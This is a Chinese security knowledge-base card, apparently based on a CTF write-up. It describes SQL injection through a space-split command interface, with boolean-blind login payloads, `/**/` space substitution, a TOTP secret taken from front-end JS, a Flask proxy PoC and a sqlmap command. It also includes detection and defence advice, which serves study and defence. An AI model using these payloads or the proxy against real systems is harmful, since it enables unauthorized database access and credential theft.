---
id: web-generic-sqli-space-delimited-command-parser-comment-space-totp
title: 按空格分词的命令式接口 SQL 注入：payload 空格换 /**/、登录回显做布尔盲注，配合前端泄露 TOTP 与本地 flask 代理跑 sqlmap
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-space-delimited-command-parser-comment-space
tags:
- sqli
- mysql
- boolean-blind
- space
- comment
- sqlmap
- totp
- command-parser
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1284
  verified_at: '2026-12-15T03:38:49+08:00'
  notes: 已对照原文与图 02/03/04/11/12/20/21 核对：空格分词限制、login xadmin+or(1)/(0)+# 两种布尔回显文案、/**/ 替换空格与 flask 代理、sqlmap 指向本地代理、ajax 盲注脚本均一致；dedup 相关卡非同链；未实机复现。
url: /docs/web/generic/sqli/web-generic-sqli-space-delimited-command-parser-comment-space-totp/
draft: false
kb_aliases:
- 空格分词 SQL 注入
- /**/ 替代空格 sqlmap
- login xadmin'or(1)# 布尔盲注
- sqlmap flask 代理
- multiplespaces tamper
- 命令行接口 SQL 注入
---

## 一句话结论

当注入点在“按空格分词”的命令式接口里（如 `GET /shell.php?a=login <user> <pass>&totp=<otp>`，后端把 `a` 按空格 split 取参数），SQL 注入 payload 里不能出现空格（会被分到后续字段/被截断）：把空格换成 MySQL 注释 `/**/` 即可注入（原文先验证 `login xadmin'or(1)# 1234` / `xadmin'or(0)# 1234`，回显 `password incorrect` 与 `user not found` 不同构成布尔 oracle）；接口每请求还要动态 TOTP（密钥就在前端 JS），于是起一个本地 flask 代理自动补 totp、把空格换成 `/**/` 后转发，再把 `http://127.0.0.1:5000/sql/username=xq17*` 交给 sqlmap 自动化盲注。

## 原理

- **命令语法 + 空格分词**：后端把 `a` 参数按空格切成 `cmd + args`（`login [username] [password]`、`targeting [a] [b]`、`launch`、`destruct`）。SQL 注入语句若含空格，会被切到其它参数里——原文明言“空格会被识别为命令的分隔符，当时被坑了一波”。
- **`/**/` 当空格**：MySQL 词法里 `/**/` 注释可以充当 token 分隔；payload 里所有空格替换为 `/**/`（代理代码：`urllib.unquote(username).replace(' ', '/**/')`）即可在保留命令分词的同时表达带空格的 SQL。原文还提到 sqlmap 自带 tamper 的路径（`locate "*multiplespaces*"` → `sqlmap/1.2.5/libexec/tamper/multiplespaces.py`），改 tamper 的效果等价。
- **布尔 oracle = 登录回显**：注入点在 login 用户名字段，`xadmin'or(1)# 1234` 回 `login fail, password incorrect.`（说明用户名条件为真、走到密码比较），`xadmin'or(0)# 1234` 回 `login fail, user not found.`（用户不存在）——两种文案可区分，能按布尔做盲注（原文前端 ajax 脚本按字符 `ascii(substr(...))` 枚举 password，约 34 位 `hint{...}`）。
- **TOTP 门禁怎么过**：每个请求都带 `totp` 参数，前端每次用 `new TOTP("GAXG24JTMZXGKZBU", 8).genOTP()`（digits=8、totp.min.js 默认 interval=5）生成。攻击者从前端 JS 拿密钥，用 `pyotp.TOTP(key, 8, interval=5).now()` 本地每请求现算（详见 TOTP 卡）。
- **sqlmap 接入**：sqlmap 不知道目标要动态 totp、也无法直接产出 `/**/` 形式（非标准界面）。做法是本地 flask 服务 `/sql/username=<username>`：把 url 解码的 username 里空格替换成 `/**/`，拼成 `a=login admi<username> admin` 再带 `totp=pyotp.now()` 请求目标并回传响应；然后 `sqlmap -u 'http://127.0.0.1:5000/sql/username=xq17*'`——sqlmap 认为在打本地 flask，实际每个请求都被代理重写成合法目标请求。
- **原文另用前端 ajax 盲注脚本**（浏览器控制台 `blind()`，async/await + `$.ajax` 逐字符发 `admin'and(ascii(substr((select password from users limit 0,1),j,1))=i)#`，`\x0a` 换行代替空格也可作空格替代）验证同一注入。

## 触发条件

- 命令式 Web 接口：请求参数按空格 split 成 `cmd args...`，其中某字段拼进 SQL（如 login 用户名）。
- 该字段无其它过滤（原文“这个注入点没有任何过滤”），只受“空格=分隔符”影响。
- 需要用 `/**/` 等注释替代空格；若接口另有字符黑名单再接 fuzz 绕过。
- 每个请求带动态 TOTP：需从前端拿到密钥/参数本地生成（见关联卡）。
- 回显/文案存在可区分真假的布尔信号（login fail 两种文案）。

## 利用步骤

1. 确认分词：`a=login admin admin` 正常返回 login fail；加空格/无空格观察字段如何被切。
2. 验证注入：`a=login xadmin'or(1)# 1234`（password incorrect）vs `a=login xadmin'or(0)# 1234`（user not found）→ 布尔 oracle。
3. 捞密钥：前端 JS 找 TOTP 生成（`new TOTP(key, 8)`、interval 5）→ pyotp 本地生成。
4. 起 flask 代理（`/sql/username=<username>`，空格→`/**/`，自动带 totp），`sqlmap -u http://127.0.0.1:5000/sql/username=xq17*` 跑注（或浏览器控制台 ajax 盲注脚本逐字符枚举）。
5. 从 `users` 表盲注出 password（原文得到 `hint{...sh0w_hiiintttt_23333}` 作为下一步 hidden command 提示）。

## PoC

```python
# flask 代理要点（节选原文 exp）
@app.route('/sql/username=<username>')
def attack_sql(username):
    username = urllib.unquote(username).replace(' ', '/**/')     # 空格 -> /**/
    params = {'a': 'login admi%s admin' % username,
              'totp': pyotp.TOTP('GAXG24JTMZXGKZBU', 8, interval=5).now()}
    r = requests.get('http://target:8090/shell.php', params=params)
    return r.content
```

```
# 布尔盲注验证
a=login xadmin'or(1)# 1234   -> login fail, password incorrect.
a=login xadmin'or(0)# 1234   -> login fail, user not found.

# sqlmap 指向本地代理
sqlmap -u 'http://127.0.0.1:5000/sql/username=xq17*'
```

## 变体与关联

- `explode(" ",$id)[0]` 截断空格 + `/**/` 替代的其它案例：[[web-generic-sqli-mysql-load-file-root-directory-listing-freebsd]]、[[web-generic-sqli-mysql-outfile-upload-dir-writable-discovery-webshell]]。
- 空格被过滤时注释替代思路：[[web-generic-sqli-nested-comment-space-bypass-backtick-table]]（含 `/**/` 被删时的 `/*/**/*/` 嵌套）。
- TOTP 前端密钥复现：[[web-generic-auth-client-side-totp-js-secret-replay-pyotp]]。
- 后续 hidden command 与 PHP 双引号复杂语法代码注入：[[web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection]]。

## 检测与防御

- 检测：`a` 参数出现 `/**/`、`'or(`、`#` 等 SQL 片段；同一用户短时大量 login 失败但 TOTP 均合法（自动化盲注特征）；TOTP 调用频率异常。
- 防御：命令接口别用字符串拼接 SQL（参数化查询）；对参数做类型/字符白名单；TOTP 密钥不下发前端；失败响应统一文案（不给布尔 oracle）；频率限制 + 告警。
